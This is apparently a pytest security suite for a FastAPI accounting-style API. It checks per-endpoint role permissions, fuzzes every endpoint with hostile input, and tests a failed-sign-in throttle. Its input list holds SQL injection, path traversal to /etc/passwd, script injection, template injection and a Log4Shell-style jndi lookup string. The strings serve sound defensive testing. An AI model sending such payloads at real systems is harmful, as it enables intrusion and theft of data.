"""Security across the whole API, endpoint by endpoint.

1. Who may call what: every endpoint's real requirement (read from its code) must match the
   table below, so a new endpoint can't be added without deciding who may use it. Then every
   endpoint is called with no session and as each role, and must answer as the table says.
2. Hostile input: SQL, script, path tricks, huge and odd values in every path part, query
   setting and body field. Nothing may fail with a server error or show internals.
3. A limit on failed sign-ins from one network address.
"""

from __future__ import annotations

import inspect
from collections.abc import Iterator
from dataclasses import dataclass
from typing import Any
from urllib.parse import quote

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api import ai as ai_api
from app.api import auth as auth_api
from app.api import deps
from app.api import documents as documents_api
from app.api import lookups as lookups_api
from app.api import money as money_api
from app.api import quickbooks as quickbooks_api
from app.api import users as users_api
from app.auth.permissions import ROLE_PERMISSIONS, Permission, Role
from app.auth.throttle import Throttle

from .helpers import (
    PASSWORD,
    Company,
    SignedIn,
    client_for,
    invite_and_join,
    login_ok,
    owner_with_2fa,
)

pytestmark = pytest.mark.db

P = Permission
PUBLIC, ANY, SETUP, FULL = "public", "any session", "2FA setup", "signed in"

# Who may call each endpoint. Adding an endpoint means adding it here.
ACCESS: dict[tuple[str, str], str | Permission] = {
    ("GET", "/api/health"): PUBLIC,
    ("GET", "/api/version"): PUBLIC,
    ("POST", "/api/auth/login"): PUBLIC,
    ("POST", "/api/auth/accept-invite"): PUBLIC,
    ("POST", "/api/auth/login/verify"): ANY,
    ("POST", "/api/auth/logout"): ANY,
    ("GET", "/api/auth/me"): ANY,
    ("POST", "/api/auth/2fa/setup"): SETUP,
    ("POST", "/api/auth/2fa/enable"): SETUP,
    ("GET", "/api/users"): P.MANAGE_USERS,
    ("POST", "/api/users/invites"): P.MANAGE_USERS,
    ("POST", "/api/users/{user_id}/reset-2fa"): P.MANAGE_USERS,
    ("GET", "/api/ai/models"): FULL,
    ("GET", "/api/ai/settings"): FULL,
    ("PUT", "/api/ai/settings"): P.MANAGE_COMPANY,
    ("POST", "/api/ai/test"): P.MANAGE_COMPANY,
    ("POST", "/api/ai/ask"): P.USE_ASSISTANT,
    ("POST", "/api/documents"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/documents"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/documents/reference"): P.UPLOAD_DOCUMENTS,
    ("POST", "/api/documents/new"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/documents/{doc_id}"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/documents/{doc_id}/file"): P.UPLOAD_DOCUMENTS,
    ("POST", "/api/documents/{doc_id}/read"): P.UPLOAD_DOCUMENTS,
    ("DELETE", "/api/documents/{doc_id}"): P.UPLOAD_DOCUMENTS,
    ("POST", "/api/documents/{doc_id}/draft"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/documents/{doc_id}/draft"): P.UPLOAD_DOCUMENTS,
    ("PUT", "/api/documents/{doc_id}/draft"): P.UPLOAD_DOCUMENTS,
    ("POST", "/api/documents/{doc_id}/post"): P.POST_TO_QUICKBOOKS,
    ("POST", "/api/documents/{doc_id}/check"): P.UPLOAD_DOCUMENTS,
    ("GET", "/api/money/daily"): P.VIEW_MONEY,
    ("GET", "/api/money/today"): P.VIEW_MONEY,
    ("GET", "/api/money/bills"): P.VIEW_EXPENSES,
    ("GET", "/api/money/receivables"): P.VIEW_MONEY,
    ("GET", "/api/money/revenue"): P.VIEW_MONEY,
    ("GET", "/api/dashboard"): FULL,
    ("GET", "/api/company"): FULL,
    ("PATCH", "/api/company"): P.MANAGE_COMPANY,
    ("GET", "/api/integrations/quickbooks"): FULL,
    ("POST", "/api/integrations/quickbooks/connect"): P.MANAGE_COMPANY,
    ("GET", "/api/integrations/quickbooks/callback"): PUBLIC,  # checked by its signed state
    ("GET", "/api/integrations/quickbooks/finish"): P.MANAGE_COMPANY,
    ("POST", "/api/integrations/quickbooks/disconnect"): P.MANAGE_COMPANY,
    ("POST", "/api/integrations/quickbooks/delete-data"): P.MANAGE_COMPANY,
    ("GET", "/api/integrations/quickbooks/import"): FULL,
    ("POST", "/api/integrations/quickbooks/import"): P.MANAGE_COMPANY,
    ("POST", "/api/integrations/quickbooks/sync"): P.MANAGE_COMPANY,
    ("POST", "/api/integrations/quickbooks/webhooks"): PUBLIC,  # checked by Intuit's signature
    ("GET", "/api/customers"): P.VIEW_CUSTOMERS,
    ("GET", "/api/customers/export"): P.VIEW_CUSTOMERS,
    ("GET", "/api/customers/{customer_id}"): P.VIEW_CUSTOMERS,
    ("GET", "/api/customers/{customer_id}/invoices"): P.VIEW_PRICES,
    ("GET", "/api/customers/{customer_id}/parts"): P.VIEW_PRICES,
    ("GET", "/api/customers/{customer_id}/payments"): P.VIEW_MONEY,
    ("GET", "/api/parts"): P.VIEW_INVENTORY,
    ("GET", "/api/parts/{item_id}"): P.VIEW_INVENTORY,
    ("GET", "/api/parts/{item_id}/prices"): P.VIEW_PRICES,
    ("GET", "/api/search"): FULL,
}

# Calls that would end the session used for the rest of the test.
SESSION_ENDERS = {("POST", "/api/auth/logout")}


@dataclass(frozen=True)
class Endpoint:
    path: str
    dependant: Any


def _walk(container: Any, prefix: str = "") -> Iterator[tuple[str, Endpoint]]:
    """Every endpoint, however the routers are nested (included routers, mounts)."""
    for r in getattr(container, "routes", None) or []:
        path = getattr(r, "path", "") or ""
        if getattr(r, "dependant", None) is not None and getattr(r, "methods", None):
            full = path if prefix and path.startswith(prefix) else prefix + path
            for method in sorted(set(r.methods) - {"HEAD"}):
                yield method, Endpoint(full, r.dependant)
            continue
        child = r if getattr(r, "routes", None) else getattr(r, "app", None)
        if child is not None and child is not container:
            yield from _walk(child, prefix + path)


# The API's routers. FastAPI may attach included routers to the app lazily, so they're read
# here too; the test below checks against the published API description that none is missed.
ROUTERS = (
    ai_api.router,
    auth_api.router,
    documents_api.router,
    lookups_api.router,
    money_api.router,
    quickbooks_api.router,
    users_api.router,
)


def routes(app: FastAPI) -> Iterator[tuple[str, Endpoint]]:
    seen: set[tuple[str, str]] = set()
    found = list(_walk(app))
    for router in ROUTERS:
        found += list(_walk(router, router.prefix))
    for method, endpoint in found:
        if (method, endpoint.path) not in seen:
            seen.add((method, endpoint.path))
            yield method, endpoint


def requirement(route: Endpoint) -> str | Permission:
    """What the endpoint's dependencies actually demand."""
    found: set[str] = set()
    permissions: set[Permission] = set()

    def walk(dependant: Any) -> None:
        call = dependant.call
        if call is deps.any_session:
            found.add(ANY)
        elif call is deps.session_allowing_2fa_setup:
            found.add(SETUP)
        elif call is deps.full_session:
            found.add(FULL)
        elif getattr(call, "__qualname__", "").startswith("require.<locals>"):
            permissions.add(inspect.getclosurevars(call).nonlocals["permission"])
        for sub in dependant.dependencies:
            walk(sub)

    walk(route.dependant)
    assert len(permissions) <= 1, route.path
    if permissions:
        return permissions.pop()
    for level in (FULL, SETUP, ANY):
        if level in found:
            return level
    return PUBLIC


def test_every_endpoint_is_in_the_access_table_with_its_real_requirement(app: FastAPI) -> None:
    actual = {(method, route.path): requirement(route) for method, route in routes(app)}
    shapes = [
        (type(r).__name__, getattr(r, "path", None), sorted(vars(r))[:12]) for r in app.routes
    ]
    assert len(actual) >= len(ACCESS), shapes  # if not, the routers are nested in a new way
    assert actual == ACCESS


def url(path: str, value: str = "00000000-0000-0000-0000-000000000000") -> str:
    for name in ("doc_id", "customer_id", "item_id", "user_id"):
        path = path.replace("{" + name + "}", quote(value, safe=""))
    return path


def call(client: TestClient, method: str, path: str, headers: dict[str, str], **kw: Any) -> Any:
    if method != "GET":
        kw.setdefault("json", {})
    return client.request(method, path, headers=headers, follow_redirects=False, **kw)


@pytest.fixture
def team(app: FastAPI, company: Company) -> dict[Role, SignedIn]:
    owner = owner_with_2fa(company)
    team = {Role.OWNER: owner}
    for role in (Role.MANAGER, Role.SALES, Role.VIEWER):
        email = f"{role.value}@{company.slug}.example.com"
        client = invite_and_join(app, owner, company.slug, email, role.value)
        team[role] = SignedIn(client, login_ok(client, email), "")
    return team


def test_each_role_gets_exactly_what_the_table_allows(
    app: FastAPI, company: Company, team: dict[Role, SignedIn]
) -> None:
    stranger = client_for(app, company.slug)
    wrong: list[str] = []
    for (method, path), needs in ACCESS.items():
        if needs == PUBLIC:
            continue
        r = call(stranger, method, url(path), {})
        if r.status_code != 401:
            wrong.append(f"{method} {path} with no session: {r.status_code}")
        if (method, path) in SESSION_ENDERS:
            continue
        for role, member in team.items():
            r = call(member.client, method, url(path), member.headers)
            allowed = not isinstance(needs, Permission) or needs in ROLE_PERMISSIONS[role]
            refused = r.status_code == 403 and "role" in r.text
            if allowed == refused or r.status_code == 401:
                wrong.append(f"{method} {path} as {role.value}: {r.status_code} {r.text[:80]}")
    assert wrong == []


# ---------------------------------------------------------------------------------------------
# Hostile input
# ---------------------------------------------------------------------------------------------

HOSTILE = [
    "' OR '1'='1",
    "1; DROP TABLE customers; --",
    "') UNION SELECT password_hash FROM users --",
    "../../../etc/passwd",
    "..%2f..%2fetc%2fpasswd",
    "<script>alert(1)</script>",
    "{{7*7}}${7*7}",
    "${jndi:ldap://example.com/a}",
    "%s%s%s%n",
    "\x00\x01\x1b[31m",
    "‮​",
    "😀" * 300,
    "A" * 20_000,
    "-1",
    "0",
    "99999999999999999999999999",
    "NaN",
    "1e309",
    "true",
    "",
    " ",
]

BODIES: list[Any] = [
    [],
    "a string",
    None,
    12,
    {"x": "A" * 200_000},
    {"a": {"a": {"a": {"a": {"a": {"a": {"a": {"a": {}}}}}}}}},
]

LEAKS = ("Traceback", "psycopg", "sqlalchemy", 'File "/', "SELECT ", "pg_catalog")


def body_fields(route: Endpoint) -> list[str]:
    body = route.dependant.body_params
    if not body:
        return []
    model = body[0].field_info.annotation  # type: ignore[attr-defined]
    return list(getattr(model, "model_fields", {}) or {})


def test_hostile_input_never_breaks_anything_or_shows_internals(
    app: FastAPI, company: Company, team: dict[Role, SignedIn]
) -> None:
    owner = team[Role.OWNER]
    problems: list[str] = []
    calls = 0

    def check(method: str, path: str, label: str, **kw: Any) -> None:
        nonlocal calls
        calls += 1
        r = call(owner.client, method, path, owner.headers, **kw)
        # QuickBooks change notices answer 503 on purpose while their secret isn't set up.
        unset = r.status_code == 503 and r.json() == {"detail": "Webhooks are not set up."}
        if (r.status_code >= 500 and not unset) or any(leak in r.text for leak in LEAKS):
            problems.append(f"{method} {path} {label}: {r.status_code} {r.text[:120]}")

    for method, route in routes(app):
        if (method, route.path) in SESSION_ENDERS:
            continue
        has_path = "{" in route.path
        for value in HOSTILE:
            if has_path:
                check(method, url(route.path, value), f"path={value[:20]!r}")
            for param in route.dependant.query_params:
                check(method, url(route.path), f"{param.alias}={value[:20]!r}",
                      params={param.alias: value})  # fmt: skip
            fields = body_fields(route)
            if fields and method != "GET":
                check(method, url(route.path), f"fields={value[:20]!r}",
                      json=dict.fromkeys(fields, value))  # fmt: skip
        if method != "GET":
            for body in BODIES:
                check(method, url(route.path), f"body={str(body)[:20]!r}", json=body)
    assert problems == []
    assert calls > 1000  # every endpoint really was tried


# ---------------------------------------------------------------------------------------------
# Failed sign-ins from one address
# ---------------------------------------------------------------------------------------------


def test_the_throttle_counts_failures_in_a_window() -> None:
    now = [0.0]
    t = Throttle(limit=3, window=60, clock=lambda: now[0], max_keys=2)
    for _ in range(3):
        assert t.wait("a") == 0
        t.failed("a")
    assert t.wait("a") == 61  # until the first failure is a minute old
    now[0] = 30
    assert t.wait("a") == 31
    t.failed("b")
    t.failed("c")  # a third address: the least recent one is dropped, memory stays bounded
    assert set(t._failures) == {"b", "c"} and t.wait("a") == 0
    now[0] = 1000
    assert t.wait("b") == 0 and "b" not in t._failures  # aged out, and forgotten
    off = Throttle(limit=0)
    off.failed("a")
    assert off.wait("a") == 0 and not off._failures


def test_too_many_failed_sign_ins_from_one_address_are_stopped(
    app: FastAPI, company: Company
) -> None:
    now = [0.0]
    saved = app.state.sign_in_throttle
    app.state.sign_in_throttle = Throttle(limit=4, window=600, clock=lambda: now[0])
    try:
        c = company.client
        attacker = {"cf-connecting-ip": "203.0.113.9"}
        for n in range(4):  # one guess at each of four accounts: no account gets locked
            r = c.post("/api/auth/login", json={"email": f"u{n}@x.example", "password": "guess"},
                       headers=attacker)  # fmt: skip
            assert r.status_code == 401
        right = {"email": company.owner_email, "password": PASSWORD}
        blocked = c.post("/api/auth/login", json=right, headers=attacker)
        assert blocked.status_code == 429 and blocked.headers["retry-after"] == "601"
        assert "Too many failed sign-ins" in blocked.json()["detail"]
        # Someone else, on another network, is not affected.
        assert (
            c.post(
                "/api/auth/login", json=right, headers={"cf-connecting-ip": "198.51.100.7"}
            ).status_code
            == 200
        )

        bad_invite = {"token": "x" * 30, "full_name": "Eve", "password": "long enough password!"}
        assert (
            c.post("/api/auth/accept-invite", json=bad_invite, headers=attacker).status_code == 429
        )
        now[0] = 601
        assert c.post("/api/auth/login", json=right, headers=attacker).status_code == 200
        for _ in range(4):
            assert (
                c.post("/api/auth/accept-invite", json=bad_invite, headers=attacker).status_code
                == 410
            )
        assert (
            c.post("/api/auth/accept-invite", json=bad_invite, headers=attacker).status_code == 429
        )
    finally:
        app.state.sign_in_throttle = saved


def test_wrong_codes_count_too(app: FastAPI, company: Company) -> None:
    owner = owner_with_2fa(company)
    saved = app.state.sign_in_throttle
    app.state.sign_in_throttle = Throttle(limit=2, window=600)
    try:
        c = client_for(app, company.slug)
        r = c.post("/api/auth/login", json={"email": company.owner_email, "password": PASSWORD})
        headers = {"x-csrf-token": r.json()["csrf_token"]}
        for _ in range(2):
            assert (
                c.post(
                    "/api/auth/login/verify", json={"code": "000000"}, headers=headers
                ).status_code
                == 401
            )
        assert (
            c.post("/api/auth/login/verify", json={"code": "000000"}, headers=headers).status_code
            == 429
        )
        assert owner.secret  # the owner's own session is untouched
    finally:
        app.state.sign_in_throttle = saved
